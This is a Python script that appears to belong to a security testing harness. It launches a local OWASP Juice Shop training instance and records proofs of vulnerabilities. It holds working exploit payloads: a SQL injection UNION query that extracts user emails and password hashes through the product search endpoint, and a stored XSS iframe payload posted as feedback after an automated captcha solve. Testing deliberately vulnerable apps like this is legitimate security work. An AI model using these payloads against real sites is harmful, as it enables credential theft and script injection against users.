"""Fifth retry: J24 full-body UNION check, J03 string captcha answer."""
import json, os, sys
from urllib.parse import quote
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from manual_proofs import req, jreq, start, stop, wait_ready
from retry4_proofs import solve_captcha

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PROOFS = json.load(open(os.path.join(HERE, "proofs", "proofs.json")))


def rec(pid, app, desc, ok, evidence):
    PROOFS[pid] = {"app": app, "description": desc, "result": "pass" if ok else "fail",
                   "evidence": str(evidence)[:400]}
    print(f"[{'PASS' if ok else 'FAIL'}] {pid}: {desc} :: {str(evidence)[:240]}")


def main():
    juice_dir = os.path.join(HERE, "external", "juice-shop")
    proc = start(["node", "build/app"], cwd=juice_dir, env_extra={"NODE_ENV": "production"})
    b = "http://127.0.0.1:3000"
    try:
        wait_ready(b, 240)
        cols = ",".join(["id", "email", "password"] + ["NULL"] * 7)
        p = f"')) UNION SELECT {cols} FROM Users--"
        s, _, body = req(b + "/rest/products/search?q=" + quote(p))
        idx = body.find("admin@juice-sh.op")
        excerpt = body[max(0, idx - 80):idx + 160] if idx >= 0 else body[:200]
        rec("J24-SQLI-SEARCH", "juice-shop", "SQLi search UNION exfiltrates user rows (10 cols)",
            idx >= 0, f"status={s} admin_at={idx} excerpt={excerpt}")
        s, _, body = jreq(b + "/rest/user/login",
                          obj={"email": "jim@juice-sh.op", "password": "ncc-1701"})
        tok = json.loads(body).get("authentication", {}).get("token", "") if s == 200 else ""
        payload = "<iframe src=\"javascript:alert('evalxss')\">"
        stored, detail = False, ""
        for attempt in range(3):
            s, _, cap = req(b + "/rest/captcha")
            capd = json.loads(cap) if s == 200 else {}
            answer = str(solve_captcha(str(capd.get("captcha", ""))))
            s, _, body = jreq(b + "/api/Feedbacks",
                              obj={"comment": payload, "rating": 5,
                                   "captchaId": capd.get("captchaId"), "captcha": answer},
                              headers={"Authorization": f"Bearer {tok}"})
            s2, _, listing = req(b + "/api/Feedbacks")
            stored = "evalxss" in listing
            detail = f"attempt={attempt} q={capd.get('captcha')!r} ans={answer!r} post={s} body={body[:120]}"
            if stored:
                break
        rec("J03-STORED-XSS", "juice-shop", "Feedback payload stored unescaped (authed, captcha-solved)",
            stored, detail)
    finally:
        stop(proc)
    json.dump(PROOFS, open(os.path.join(HERE, "proofs", "proofs.json"), "w"), indent=2)
    passed = sum(1 for v in PROOFS.values() if v["result"] == "pass")
    print(f"Proofs now: {passed}/{len(PROOFS)} pass")


if __name__ == "__main__":
    main()
